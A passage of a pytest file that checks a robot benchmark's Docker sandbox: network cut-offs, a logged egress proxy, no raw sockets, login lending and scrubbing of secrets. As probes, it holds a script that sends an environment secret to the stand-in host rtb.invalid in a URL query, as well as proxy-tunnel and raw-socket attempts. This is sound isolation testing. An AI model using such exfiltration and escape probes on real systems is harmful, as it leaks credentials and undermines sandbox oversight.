"""A solver's box in Docker, as a trial makes it (rtb/trial/trial.py): what it can reach, read and keep, and what it
senses there by each robot's own client. The images are built from this checkout first (`RTB_SEAL_TAG` names them apart
from another's)."""

import hashlib
import http.server
import ipaddress
import json
import subprocess
import textwrap
import threading
import time
import uuid
import xml.etree.ElementTree as ElementTree
from pathlib import Path

import numpy as np
import pytest
from budgets import BUSY_CLIENT, TEST_CLIENT
from PIL import Image

from rtb.__main__ import main
from rtb.box import login, network, presets, subnets
from rtb.box import solver as box_solver
from rtb.box.network import WayOut
from rtb.box.share import Share
from rtb.box.solver import Ran, Solver
from rtb.core.pairs import case_for
from rtb.core.reference_time import reference_time
from rtb.core.runner import RunVoid, refuse_void, until_counted
from rtb.hosts import docker_cli, gpus
from rtb.install import doctor
from rtb.install import images as installed
from rtb.kits.wire import kit_link
from rtb.render.optics import served_hz
from rtb.trial import boxes, wiring
from rtb.trial import play as episode_play
from rtb.trial import trial as seal

pytestmark = pytest.mark.stack

REPO = Path(__file__).resolve().parents[1]
ROBOT = "holybro_x500"  # where any robot will do: its PX4 runs in the world's container, so it needs no image more
CASE = REPO / "tests" / "fixtures" / "w01.yaml"
CAMERA_OFF = CASE.with_name("c01.yaml")  # its robot's camera is switched off, whichever robot is swapped in


def counted_episode(tmp_path: Path, robot: str, agent, *, case: Path = CASE, camera=False) -> tuple:
    """A sealed episode of `robot` that counts, in which `agent(episode)` runs: what that returned, the result, its
    folder and its trial."""
    tries = iter(range(1, 100))

    def once() -> tuple:
        folder = tmp_path / f"episode{next(tries)}"
        with seal.Trial(case, 0, folder, robot=robot, camera=camera, share=TEST_CLIENT) as episode:
            run = agent(episode)
            result = episode.result()
        if result is not None:
            refuse_void({"case": case.stem, "robot": robot, "seed": 0, **result})
        return run, result, folder, episode

    return until_counted(once)


@pytest.fixture(scope="module")
def images():
    if not docker_cli.docker_ready():
        pytest.skip("Docker is not running")
    seal.build()


@pytest.fixture(scope="module")
def camera_images(images):
    if missing := doctor.missing_assets():
        pytest.skip(f"assets are not downloaded: {', '.join(missing[:3])}")
    if gpus.chosen() == gpus.CPU:
        pytest.skip("Docker cannot give a container the GPU")


# --------------------------------------------------------------------------------------------------- what a box reaches
@pytest.mark.manual
@pytest.mark.parametrize("agent", presets.PRESET_NAMES)
def test_a_coding_agent_brings_none_of_its_owners_account_into_the_box(images, agent):
    """No mail, calendar or files, and no skills or plugins kept in the account, which a first session fetches and a
    second has. The model named doesn't exist, so this costs nothing."""
    if not login.KINDS[agent].here().is_file():
        pytest.skip(f"this machine isn't signed in to {agent}")
    solver, box = presets.resolve(agent, logins=[agent], env={"MODEL": "none"}), f"rtb-agent-{uuid.uuid4().hex[:8]}"
    boxes.start(box, installed.ref("agent"))
    try:
        for _ in range(2):
            ran = box_solver.run(solver, "Say hi.", box, 60.0, lent=login.lend(solver.logins, box))
            assert "none" in ran.stdout, ran.stderr  # it signed in, and was told that there is no such model
            if agent == "codex":
                kept = "cd ~/.codex && ls -d plugins cache/codex_apps* 2>/dev/null; true"
                assert docker_cli.docker("exec", box, "sh", "-c", kept) == ""
            else:
                had = next(e for line in ran.stdout.splitlines() if (e := json.loads(line)).get("subtype") == "init")
                assert ([m["name"] for m in had["mcp_servers"]], [s for s in had["skills"] if ":" in s]) == ([], [])
                assert {"Bash", "WebSearch"} < set(had["tools"])
            time.sleep(3)
    finally:
        docker_cli.docker("rm", "-f", box)


PEER = textwrap.dedent(f"""
    import ipaddress, socket, threading, time

    here = ipaddress.ip_interface(socket.gethostbyname(socket.gethostname()) + "/{subnets.PREFIX}").network

    def cast():  # to everyone on the network, as a robot's discovery goes
        out = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        out.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        while True:
            out.sendto(b"here", (str(here.broadcast_address), 9999))
            time.sleep(0.02)

    def echo(held):
        while said := held.recv(64):
            held.sendall(said)

    threading.Thread(target=cast, daemon=True).start()
    server = socket.create_server(("", 8000))
    while True:
        threading.Thread(target=echo, args=(server.accept()[0],), daemon=True).start()
""")
ACROSS = textwrap.dedent("""
    import json, socket, sys, time

    heard = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    heard.bind(("", 9999))
    there = {name: socket.gethostbyname(name) for name in ("robot", "proxy")}

    def answers(sock):
        try:
            sock.settimeout(1.0)
            sock.sendall(b"hello")
            return sock.recv(64) == b"hello"
        except OSError:
            return False

    def new(name):
        try:
            return answers(socket.create_connection((there[name], 8000), timeout=1.0))
        except OSError:
            return False

    def casts():
        heard.setblocking(False)
        try:
            while heard.recv(64):  # what came before now
                pass
        except BlockingIOError:
            pass
        heard.setblocking(True)
        heard.settimeout(0.1)
        who, end = set(), time.monotonic() + 0.3
        while time.monotonic() < end:
            try:
                who.add(heard.recvfrom(64)[1][0])
            except OSError:
                pass
        return sorted(name for name, ip in there.items() if ip in who)

    held = {name: socket.create_connection((there[name], 8000), timeout=2.0) for name in there}
    for _ in sys.stdin:
        print(json.dumps({"new": [n for n in there if new(n)], "held": [n for n in there if answers(held[n])],
                          "heard": casts()}), flush=True)
""")


@pytest.mark.parametrize("spares_the_proxy", [True, False])
def test_at_the_cut_a_box_loses_the_robot_and_keeps_its_way_out(images, tmp_path, spares_the_proxy):
    """By new connections, held ones and broadcasts. On its proxy's held connection a solver whose last close ends its
    trial still hears its model's last answer. A box with no proxy loses the interface."""
    name = f"rtb-seal-test-{uuid.uuid4().hex[:8]}"
    world, python = seal.IMAGES["world"], "/rtb/.venv/bin/python"
    out = tmp_path / "out"
    out.mkdir()
    subnets.make_network(name)
    try:
        for peer in ("robot", "proxy"):
            docker_cli.docker("run", "-d", "--name", f"{name}-{peer}", "--network", name, "--network-alias", peer,
                              "--entrypoint", python, world, "-c", PEER)
        docker_cli.docker("run", "-d", "--name", f"{name}-box", "--network", name, "--cap-drop", "ALL",
                          "--entrypoint", "sleep", world, "300")
        proxy = wiring.address_on(f"{name}-proxy", name) if spares_the_proxy else None
        docker_cli.docker("run", "-d", "--name", f"{name}-cut", "--network", f"container:{name}-box", "--cap-add",
                          "NET_ADMIN", "-v", f"{out}:/out", "-e", f"{wiring.CUT_IF}=eth0", "--entrypoint", "sh", world,
                          "-c", wiring.cutter_script("cut", seal.CUT_DONE, proxy))
        time.sleep(1.0)  # the peers listen, and the cutter waits for the mark
        with subprocess.Popen(["docker", "exec", "-i", f"{name}-box", python, "-c", ACROSS], stdin=subprocess.PIPE,
                              stdout=subprocess.PIPE, text=True) as box:
            def reached() -> dict:
                box.stdin.write("now\n")
                box.stdin.flush()
                return json.loads(box.stdout.readline())

            both = ["robot", "proxy"]
            before = reached()
            assert before == {"new": both, "held": both, "heard": sorted(both)}, before
            (out / "cut").touch()
            until = time.monotonic() + 5.0
            while (done := wiring.cut_done(out / seal.CUT_DONE)) is None and time.monotonic() < until:
                time.sleep(0.02)
            assert done is not None and done[1] == ("apart" if spares_the_proxy else "down"), done
            after, left = reached(), ["proxy"] if spares_the_proxy else []
            assert after == {"new": left, "held": left, "heard": left}, after
            box.stdin.close()
    finally:
        subprocess.run(["docker", "rm", "-f", *(f"{name}-{part}" for part in ("cut", "box", "robot", "proxy"))],
                       capture_output=True)
        subprocess.run(["docker", "network", "rm", name], capture_output=True)


def test_nothing_of_rtbs_is_readable_from_a_box(images, tmp_path):
    """No file of it says RoboTaskBench or is a case, world, preset or baseline. Nothing is named for RTB but the task
    channel, its command and the Fast DDS profile. Its only mount is the channel's volume, `/work` is empty and its
    own, its environment says where its robot and channel are, and neither the internet nor this machine is anywhere it
    can reach."""
    files = sorted({p.name for folder in ("cases", "worlds", "tests/baselines") for p in (REPO / folder).rglob("*.*")
                    if p.suffix in (".yaml", ".json")})
    assert "h1-go.yaml" in files and "house.yaml" in files and len(files) > 100, len(files)
    with seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, way_out=WayOut(internet=False)) as episode:
        box = episode.box()

        def inside(script: str, user: str | None = None) -> str:
            return subprocess.run(["docker", "exec", *(["-u", user] if user else []), box, "sh", "-c", script],
                                  capture_output=True, text=True, timeout=300).stdout

        says = inside("grep -rIli -e robotaskbench / --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev 2>/dev/null",
                      user="0")
        named = inside("find / \\( -path /proc -o -path /sys \\) -prune -o \\( -iname '*robotaskbench*' -o -name rtb -o "
                       "-name 'rtb-*' -o -path '*/rtb/*' \\) -print 2>/dev/null", user="0").split()
        wanted = " -o ".join(f"-name '{name}'" for name in files)
        found = inside(f"find / \\( -path /proc -o -path /sys \\) -prune -o -type f \\( {wanted} \\) -print 2>/dev/null",
                       user="0").split()
        mounts = json.loads(docker_cli.docker("inspect", "-f", "{{json .Mounts}}", box))
        net = json.loads(docker_cli.docker("network", "inspect", "-f", "{{json .}}", episode.sides["robot"].network))
        env = dict(line.split("=", 1) for line in json.loads(docker_cli.docker(
            "inspect", "-f", "{{json .Config.Env}}", box)) if line.startswith(("ROBOT_", "RTB_", "HTTP", "NO_PROXY")))
        work = inside(f"ls -A {seal.WORK} | wc -l; touch {seal.WORK}/mine && echo mine; id -u; ls -A {boxes.BOX_RUN}")
        out = [episode.run(["python3", "-c", f"import socket; socket.create_connection({where}, timeout=3)"])
               for where in (("pypi.org", 443), ("1.1.1.1", 443), ("host.docker.internal", 5555))]
        channel = episode.run(["rtb-task", "status"])
    assert says == "", says
    assert sorted(named) == ["/etc/rtb", "/etc/rtb/ros2", "/etc/rtb/ros2/fastdds.xml", boxes.BOX_RUN, boxes.BOX_TASKS,
                             boxes.TASK_COMMAND], named
    assert found == [], found
    assert [(m["Type"], m["Destination"]) for m in mounts] == [("volume", boxes.BOX_RUN)], mounts
    assert env == {"ROBOT_HOST": episode.sides["robot"].address, "RTB_TASKS": boxes.BOX_TASKS}, env
    count, wrote, uid, shared = work.split()
    assert (count, wrote, shared) == ("0", "mine", seal.TASKS) and uid != "0", work
    assert net["Internal"] and net["Options"][subnets.NO_HOST_ADDRESS.split("=")[0]] == "true", net
    assert all(tried.returncode != 0 for tried in out), [tried.args for tried in out if tried.returncode == 0]
    assert channel.returncode == 0 and json.loads(channel.stdout)["over"] is False, (channel.stdout, channel.stderr)
    kept = tmp_path / "episode" / "solver" / "work"
    assert [p.name for p in kept.iterdir()] == ["mine"]  # what a solver leaves there is kept with the trial


INFERENCE_AGENT = textwrap.dedent("""
    import json, os, shutil, subprocess, urllib.error, urllib.request

    def get(url):  # through the proxy, as HTTP_PROXY and HTTPS_PROXY say
        try:
            return urllib.request.urlopen(url, timeout=20).read().decode().strip()
        except urllib.error.HTTPError as e:
            return f"HTTP {e.code}"
        except OSError as e:
            return f"refused: {e}"

    gpu = subprocess.run(["nvidia-smi", "-L"], capture_output=True, text=True).stdout if shutil.which("nvidia-smi") else ""
    print(json.dumps({"served": get(f"http://host.docker.internal:{os.environ['SERVED_PORT']}/v1"),
                      "other_port": get(f"http://host.docker.internal:{os.environ['OTHER_PORT']}/"),
                      "internet": get("https://pypi.org/simple/"), "gpu": gpu}), flush=True)
""")


@pytest.mark.manual
def test_a_box_with_no_internet_reaches_the_server_its_run_names_alone_and_a_solver_may_have_the_gpu(images, tmp_path):
    """Through the proxy, by `reach: [host:PORT]`: not another port of this machine, and not the internet. It has the
    machine's GPU only with `gpu` in its share."""
    class Policy(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(f"policy on {self.server.server_port}".encode())

        def log_message(self, *args):
            pass

    servers = [http.server.ThreadingHTTPServer(("0.0.0.0", 0), Policy) for _ in range(2)]
    for server in servers:
        threading.Thread(target=server.serve_forever, daemon=True).start()
    served, other = (server.server_port for server in servers)
    try:
        has_gpu = bool(gpus.candidates())
        reports = {}
        for gpu in ((False, True) if has_gpu else (False,)):
            with seal.Trial(CASE, 0, tmp_path / f"gpu-{gpu}", robot=ROBOT, camera=False,
                            way_out=WayOut.of(False, [f"host:{served}"]), first_word_s=5,
                            share=Share(gpu=gpu)) as e:
                run = e.run(["python", "-c", INFERENCE_AGENT], env={"OTHER_PORT": str(other),
                                                                    "SERVED_PORT": str(served)}, timeout_s=120)
            assert run.returncode == 0, run.stderr[-3000:]
            reports[gpu] = json.loads(run.stdout.strip().splitlines()[-1])
    finally:
        for server in servers:
            server.shutdown()
    out = reports[False]
    assert out["served"] == f"policy on {served}", out
    assert out["other_port"].startswith("HTTP 403") and out["internet"].startswith(("HTTP 403", "refused")), out
    assert out["gpu"] == "", out
    if has_gpu:
        assert reports[True]["gpu"].startswith("GPU 0:"), reports[True]


HOME_AGENT = textwrap.dedent("""
    import json, os, socket, sys, urllib.error, urllib.request

    def get(url):  # through the proxy, as HTTP_PROXY says
        try:
            return urllib.request.urlopen(url, timeout=20).read().decode().strip()
        except urllib.error.HTTPError as e:
            return f"HTTP {e.code}"

    def tunnel(target):  # a CONNECT through the proxy, then a request inside the tunnel
        sock = socket.create_connection(("proxy", 8888), timeout=20)
        sock.sendall(f"CONNECT {target} HTTP/1.1\\r\\nHost: {target}\\r\\n\\r\\n".encode())
        status = sock.recv(4096).split(b"\\r\\n")[0].decode()
        if " 200 " not in status:
            return status
        sock.sendall(b"GET / HTTP/1.0\\r\\n\\r\\n")
        reply = b""
        while chunk := sock.recv(4096):
            reply += chunk
        return reply.decode().split("\\r\\n\\r\\n", 1)[1].strip()

    standin, world = os.environ["STANDIN"], os.environ["ROBOT_HOST"] + ":14550"  # the world's own address
    steps = {"public": lambda: {"get": get(f"http://{standin}:8080/"), "connect": tunnel(f"{standin}:8080")},
             "pinned": lambda: {"pinned": get("http://pinned.test:8080/")}, "world": lambda: {"world": tunnel(world)}}
    print(json.dumps(steps[sys.argv[1]]()), flush=True)
""")


def _rejected(proxy: str) -> dict[str, int]:
    """Packets each of the fence's REJECT rules has refused in the proxy's namespace, by the range it covers."""
    rules = docker_cli.docker("run", "--rm", "--network", f"container:{proxy}", "--cap-add", "NET_ADMIN", "--entrypoint",
                              "iptables", seal.IMAGES["proxy"], "-L", "OUTPUT", "-n", "-v", "-x").splitlines()
    return {line.split()[8]: int(line.split()[0]) for line in rules if " REJECT " in line}


def test_a_box_reaches_the_internet_through_a_logged_proxy_and_never_a_private_address(images, tmp_path):
    """The internet's stand-in is a web server on 198.18.0.0/24 (RFC 2544's benchmark range, not private). A name that
    resolves to a private address, and the world's own, are refused each by its range's own rule. The proxy forwards
    nothing past the fence, and even a root in the box opens no raw socket."""
    tag = uuid.uuid4().hex[:8]
    net, standin = f"rtb-standin-net-{tag}", f"rtb-standin-{tag}"
    try:
        docker_cli.docker("network", "create", "--internal", "--subnet", "198.18.0.0/24", net)
        docker_cli.docker("run", "-d", "--name", standin, "--network", net, "--entrypoint", "sh", seal.IMAGES["agent"],
                          "-c", "mkdir /tmp/www && cd /tmp/www && echo the stand-in internet > index.html && "
                                "exec python -m http.server 8080")
        with seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, camera=False, share=TEST_CLIENT, way_out=WayOut(),
                       first_word_s=5) as ep:
            side = ep.sides["robot"]
            docker_cli.docker("network", "connect", net, side.proxy)
            docker_cli.docker("exec", side.proxy, "sh", "-c", "echo '10.0.0.5 pinned.test' >> /etc/hosts")
            world = f"{side.address}:14550"
            world_ip = ipaddress.ip_address(side.address)
            world_range = next(r for r in network.PRIVATE if world_ip in ipaddress.ip_network(r))
            assert world_range != "10.0.0.0/8", f"the world is at {side.address}, in the pinned name's range"
            agent = ep.box()
            forwarding = docker_cli.docker("exec", side.proxy, "cat", "/proc/sys/net/ipv4/ip_forward")
            policy = docker_cli.docker("run", "--rm", "--network", f"container:{side.proxy}", "--cap-add",
                                       "NET_ADMIN", "--entrypoint", "iptables", seal.IMAGES["proxy"], "-S", "FORWARD")
            raw = subprocess.run(["docker", "exec", "-u", "0", agent, "python", "-c",
                                  "import socket; socket.socket(socket.AF_PACKET, socket.SOCK_RAW)"],
                                 capture_output=True, text=True, timeout=60)

            def step(name):  # what the agent saw, then the fence's counters
                run = subprocess.run(["docker", "exec", "-e", f"STANDIN={standin}", agent, "python", "-c", HOME_AGENT,
                                      name], capture_output=True, text=True, timeout=120)
                assert run.returncode == 0, run.stderr[-3000:]
                return json.loads(run.stdout.strip().splitlines()[-1]), _rejected(side.proxy)

            assert set(_rejected(side.proxy).values()) == {0}
            public, after_public = step("public")
            pinned, after_pinned = step("pinned")
            at_world, after_world = step("world")
    finally:
        docker_cli.docker("rm", "-f", standin, check=False)
        docker_cli.docker("network", "rm", net, check=False)
    assert forwarding == "0" and "-P FORWARD DROP" in policy, (forwarding, policy)
    assert raw.returncode != 0 and "Operation not permitted" in raw.stderr, raw.stderr[-500:]
    assert public["get"] == public["connect"] == "the stand-in internet", public
    assert pinned["pinned"] == "HTTP 500" and at_world["world"].startswith("HTTP/1.1 500"), (pinned, at_world)
    assert set(after_public.values()) == {0}, after_public
    assert after_pinned["10.0.0.0/8"] > 0 and after_pinned[world_range] == 0, after_pinned
    assert after_world["10.0.0.0/8"] == after_pinned["10.0.0.0/8"] and after_world[world_range] > 0, after_world
    log = (tmp_path / "episode" / "solver" / "proxy.log").read_text(encoding="utf-8")
    assert f"GET http://{standin}:8080/" in log and f"CONNECT {standin}:8080" in log, log
    assert "GET http://pinned.test:8080/" in log and f"CONNECT {world}" in log, log


LINK_PROBE = textwrap.dedent("""
    import json, os, socket, time
    rtts = []
    for _ in range(100):  # TCP's first packet and its answer: one each way, answered by the world's kernel at once
        t = time.perf_counter()
        try:
            socket.create_connection((os.environ["ROBOT_HOST"], 7555), timeout=5).close()
        except ConnectionRefusedError:  # nothing listens there for a box
            pass
        rtts.append((time.perf_counter() - t) * 1000)
        time.sleep(0.02)
    caps = next(line.split()[1] for line in open("/proc/self/status") if line.startswith("CapEff"))
    print(json.dumps({"rtts": sorted(rtts), "caps": caps}), flush=True)
""")


def test_the_seal_lays_the_robots_radio_on_the_network_and_the_agent_cannot_lift_it(images, tmp_path):
    """A round trip to the robot takes about two of the radio's delays (rtb/kits/wire.py's `WIFI`) more than without
    it. The solver's processes hold no capability."""
    radio = kit_link(ROBOT).radio
    medians = {}
    for laid in (True, False):
        with seal.Trial(CASE, 0, tmp_path / f"episode-{laid}", robot=ROBOT, camera=False, share=TEST_CLIENT, link=laid,
                       first_word_s=30) as episode:
            run = episode.run(["python", "-c", LINK_PROBE], timeout_s=60)
        assert run.returncode == 0, run.stderr[-2000:]
        report = json.loads(run.stdout.strip().splitlines()[-1])
        rtts = report["rtts"]
        medians[laid] = rtts[len(rtts) // 2]
        assert int(report["caps"], 16) == 0, report["caps"]
    assert 1.5 * radio.delay_ms <= medians[True] - medians[False] <= 2 * radio.delay_ms + 8, medians
    assert medians[False] < 3.0, medians


# ------------------------------------------------------------------------------------ what a solver is lent, and leaves
def test_a_login_is_lent_to_the_box_user_alone_scrubbed_from_its_transcript_and_given_back_once_refreshed(
        images, tmp_path, monkeypatch):
    """The box's user has a copy of this machine's file, mode 600, and nothing else of the home it came from. Refreshed,
    it is given back whole; filled past any login's size, it goes back to no one."""
    home = tmp_path / "codex"
    home.mkdir()
    access, refresh = "access-" + "a" * 40, "refresh-" + "r" * 40
    (home / "auth.json").write_text(json.dumps({"tokens": {"access_token": access, "refresh_token": refresh}}))
    (home / "auth.json").chmod(0o600)
    (home / "history.jsonl").write_text("the owner's own history\n")
    monkeypatch.setenv("CODEX_HOME", str(home))
    renewed = json.dumps({"tokens": {"access_token": "access-" + "b" * 40, "refresh_token": "refresh-" + "s" * 40}})
    script = ('stat -c "%u %a" ~/.codex ~/.codex/auth.json; id -u; ls -A ~/.codex; cat ~/.codex/auth.json; echo; '
              f"printf '%s' '{renewed}' > ~/.codex/auth.json")
    agent = Solver(name="agent", command=["sh", "-c", script], logins=["codex"])
    with seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, way_out=WayOut(internet=False),
                    logins={"robot": agent.logins}) as episode:
        box = episode.box()  # its login lent as it starts, before any clock
        ran = box_solver.run(agent, "the task", box, 60.0, lent=episode.sides["robot"].lent)
        given_back, mode = (home / "auth.json").read_text(), (home / "auth.json").stat().st_mode & 0o777
        mounts = json.loads(docker_cli.docker("inspect", "-f", "{{json .Mounts}}", box))
        lent = login.lend(["codex"], box)
        docker_cli.docker("exec", box, "sh", "-c", "head -c 2000000 /dev/zero > ~/.codex/auth.json")
        filled = login.give_back(lent)
    folder, file, uid, *rest = ran.stdout.splitlines()
    assert folder == f"{uid} 700" and file == f"{uid} 600" and uid != "0", ran.stdout
    assert rest[0] == "auth.json" and "[secret]" in rest[1], ran.stdout
    assert access not in ran.stdout and refresh not in ran.stdout, ran.stdout
    assert (given_back, mode) == (renewed, 0o600) and ran.exit_code == 0
    assert ran.notes == ["the box refreshed its codex login: given back to this machine"], ran.notes
    assert [(m["Type"], m["Destination"]) for m in mounts] == [("volume", boxes.BOX_RUN)], mounts
    assert (home / "auth.json").read_text() == renewed and "which no login is" in filled[0], filled
    assert sorted(p.name for p in home.iterdir()) == ["auth.json", "history.jsonl"]  # nothing left beside it


def test_no_secret_is_kept_in_a_trials_record_wherever_its_solver_wrote_it(images, tmp_path, monkeypatch):
    """Not in its transcript, a file it left in its `/work`, its proxy's log of a request that carried it, or the
    record, whose notes name the files that held one."""
    value = f"the-secret-{uuid.uuid4().hex}"
    monkeypatch.setenv("RTB_T_SECRET", value)
    fetch = ("import os, urllib.request as u; "
             "u.urlopen('http://rtb.invalid/?k=' + os.environ['RTB_T_SECRET'], timeout=20)")
    script = ('echo "$RTB_T_SECRET" > /work/leak; echo "my key is $RTB_T_SECRET"; '
              f'python3 -c "{fetch}" 2> /dev/null; rtb-task close')
    folder = tmp_path / "trial"
    record = episode_play.play(CAMERA_OFF, 0, Solver(name="leaky", command=["sh", "-c", script],
                                                     secrets=["RTB_T_SECRET"]), folder, robot=ROBOT)
    held = [p.relative_to(folder).as_posix() for p in folder.rglob("*")
            if p.is_file() and value.encode() in p.read_bytes()]
    assert held == [] and value not in json.dumps(record), held
    assert (folder / "solver" / "work" / "leak").read_text() == "[secret]\n"
    assert "my key is [secret]" in (folder / "solver" / "transcript.jsonl").read_text()
    assert "rtb.invalid/?k=[secret]" in (folder / "solver" / "proxy.log").read_text()
    assert any("solver/work/leak" in note and "solver/proxy.log" in note for note in record["notes"]), record["notes"]


def test_a_stopped_solver_ends_in_its_box_with_what_it_started_and_the_teardown_ends_what_an_exited_one_left(
        images, tmp_path):
    """Docker leaves running what a killed `docker exec` started. What a solver that exits leaves may be its own
    controller, still driving the robot, so it runs on until the trial's teardown."""
    stalls = Solver(name="stalls", command=["sh", "-c", "sleep 600 & sleep 600"])
    exits = Solver(name="exits", command=["sh", "-c", "nohup sleep 700 > /dev/null 2>&1 & exit 0"])

    def programs(box: str) -> str:
        return docker_cli.docker("exec", box, "sh", "-c", "cat /proc/[0-9]*/cmdline | tr '\\0' ' '")

    with seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, camera=False, share=TEST_CLIENT,
                    way_out=WayOut(internet=False)) as episode:
        box = episode.box()
        stopped = box_solver.run(stalls, "", box, timeout_s=2.0)
        after_stop = programs(box)
        exited = box_solver.run(exits, "", box, timeout_s=30.0)
        after_exit = programs(box)
        episode._end_programs()  # as the teardown begins
        after_end = programs(box)
    assert stopped.stopped == box_solver.ALLOWANCE and stopped.notes == [] and "sleep 600" not in after_stop, (
        stopped.notes, after_stop)
    assert exited.stopped is None and exited.exit_code == 0 and "sleep 700" in after_exit, after_exit
    assert "sleep 700" not in after_end and "sleep infinity" in after_end, after_end


def test_a_solver_that_never_closes_is_judged_at_the_limit_and_told_the_episode_is_over(images, tmp_path):
    """The clock starts at its launch, whether it ever speaks or not. It thinks on for 10 s after the end, and is still
    answered. Once it has exited, the world ends by itself, at once."""
    saved = tmp_path / "episode" / "world" / "result.json"
    episode = seal.Trial(CASE, 0, tmp_path / "episode", robot=ROBOT, camera=False, share=TEST_CLIENT, limit_s=1.0)
    with episode:
        episode.start_clock()
        deadline = time.monotonic() + 120  # a loaded machine's wall clock runs ahead of the world's
        while not saved.exists():
            assert time.monotonic() < deadline, "the world was never judged"
            time.sleep(0.2)
        time.sleep(10.0)
        status = json.loads(episode.run(["rtb-task", "status"]).stdout)
        left = time.monotonic()
    left_s = time.monotonic() - left
    result = json.loads(saved.read_text(encoding="utf-8"))
    assert result["success_basis"] == "limit" and result["clock"]["wall_s"] >= 1.0, result
    assert status["over"] is True and status["t"] >= 1.0, status
    assert episode.world_exit == 0 and left_s < seal.CLOSE_TIMEOUT_S, (episode.world_exit, left_s)


WATCHED_AGENT = textwrap.dedent("""
    import json, sys, threading, subprocess

    def ask(op):
        return json.loads(subprocess.run(["rtb-task", op], capture_output=True, text=True).stdout)

    seen = threading.Event()  # the run goes on until the test has seen its record being written
    threading.Thread(target=lambda: (sys.stdin.readline(), seen.set()), daemon=True).start()
    while not seen.wait(0.2):
        ask("status")
    print(json.dumps(ask("close")), flush=True)
""")


def _listening(container: str) -> set[tuple[str, int]]:
    """The addresses and ports a running container listens on, by TCP."""
    out = set()
    for table in ("tcp", "tcp6"):
        for line in docker_cli.docker("exec", container, "cat", f"/proc/net/{table}", check=False).splitlines()[1:]:
            fields = line.split()
            if len(fields) > 3 and fields[3] == "0A":
                ip, port = fields[1].split(":")
                if table == "tcp":
                    ip = ".".join(str(int(ip[i:i + 2], 16)) for i in (6, 4, 2, 0))
                else:
                    ip = {"0" * 32: "::", "0" * 24 + "01000000": "::1"}.get(ip, ip)
                out.add((ip, int(port, 16)))
    return out


def test_a_trials_record_is_written_as_it_runs_where_no_box_reads_it_with_no_port_open_for_it(
        camera_images, tmp_path, monkeypatch):
    """And it replays to the world's result. With its camera switched off the world has no GPU, and makes no picture."""
    folder, seen = tmp_path / "episode", {}
    poses = folder / "world" / "poses.jsonl"

    def lines() -> list[dict]:
        whole = poses.read_text(encoding="utf-8").splitlines()[:-1] if poses.exists() else []
        return [json.loads(line) for line in whole]

    def stand_in(cfg, task, container, timeout_s, ended=None, lent=None, live=None):
        world = container.replace("rtb-agent-", "rtb-world-")
        seen["listening"] = _listening(world)
        seen["box sees /out"] = subprocess.run(["docker", "exec", container, "ls", "/out"],
                                               capture_output=True).returncode == 0
        seen["gpus"], seen["mounts"] = docker_cli.docker(
            "inspect", "-f", "{{json .HostConfig.DeviceRequests}}\n{{json .Mounts}}", world).splitlines()
        agent = subprocess.Popen(["docker", "exec", "-i", container, "python", "-c", WATCHED_AGENT],
                                 stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        deadline = time.monotonic() + 120
        while max((line.get("t", 0.0) for line in lines()), default=0.0) <= 1.0 and time.monotonic() < deadline:
            time.sleep(0.2)
        seen["while running"] = lines()
        out, err = agent.communicate(input="seen\n", timeout=120)
        return Ran(out, err, agent.returncode)

    monkeypatch.setattr(box_solver, "run", stand_in)
    record = episode_play.play(CAMERA_OFF, 0, Solver(name="stand-in", command=["true"], internet=False), folder,
                               robot=ROBOT)
    lagged = record["problems"] == ["void, world_lag: real-time lag passed 0.15 s"]  # others' work, not this test's
    assert record["valid"] or lagged, record["problems"]
    assert {port for ip, port in seen["listening"] if not ip.startswith("127.") and ip != "::1"} == set()
    assert not seen["box sees /out"]
    assert json.loads(seen["gpus"]) in (None, []) and "/usr/lib/wsl" not in seen["mounts"]
    assert max(line.get("t", 0.0) for line in seen["while running"]) > 1.0
    every = [json.loads(line) for line in poses.read_text(encoding="utf-8").splitlines()]
    assert every[-1]["over"] and every[-1]["lines"] == len(every) - 1, every[-1]
    assert not record["camera"] and not list(folder.rglob("*.mp4"))
    assert record["result"]["client_closed_t"] is not None
    assert main(["dev", "replay", str(folder)]) == 0


# ---------------------------------------------------------------------------------------------- solvers on their robots
def example(name: str) -> str:
    """The image of rtb/examples/NAME, built as its bench file's first lines say to."""
    tag = f"rtb-example-{name}{installed.TAG}:{installed.tree()}"
    subprocess.run(["docker", "build", "-q", "-t", tag, "--build-arg", f"BASE={installed.name_solver_base()}",
                    str(REPO / "rtb" / "examples" / name)], check=True, capture_output=True, timeout=1800)
    return tag


def judged(argv, tmp_path, capsys) -> tuple:
    """`rtb run`'s exit code, what it printed and its JUnit report."""
    code = main(["run", *argv, "--junit", str(tmp_path / "junit.xml"), "--out", str(tmp_path / "run")])
    return code, capsys.readouterr().out, ElementTree.parse(tmp_path / "junit.xml").getroot()


@pytest.mark.manual
def test_rtb_run_passes_a_ros_2_node_that_drives_the_turtlebot3(images, tmp_path, monkeypatch, capsys):
    """As a CI job runs it, with the camera drawn on the CPU: exit 0 and a JUnit report of a pass."""
    monkeypatch.setenv("RTB_CAMERA_DEVICE", "cpu")
    image = example("turtlebot3")
    code, out, report = judged(["rtb/examples/turtlebot3/bench.yaml", "--solver", image], tmp_path, capsys)
    assert code == 0 and "Passed: 1 of 1 lone trials succeeded" in out, out
    assert (report.get("tests"), report.get("failures"), report.get("errors")) == ("1", "0", "0"), out
    record = json.loads((tmp_path / "run" / "1-w01-turtlebot3-seed0" / "result.json").read_text(encoding="utf-8"))
    assert record["config"]["image"] == image and record["network"] == "internet", record["config"]
    camera = record["result"]["plant"]["camera"]
    assert camera["device"] == "cpu" and camera["frames"] > 0, camera


@pytest.mark.manual
def test_rtb_run_fails_the_job_when_the_robot_stops_short(images, tmp_path, monkeypatch, capsys):
    """Exit 1 and a failure where the solver stops half a metre out of the hall. It thinks on after its close, and is
    stopped its grace after the end, not at its allowance."""
    monkeypatch.setattr(box_solver, "ENDED_GRACE_S", 2.0)
    short = tmp_path / "short.yaml"
    thinks_on = "python3 /home/agent/solver/solve.py --metres 0.5; sleep 600"
    short.write_text(json.dumps({"name": "short", "robots": ["turtlebot3"],
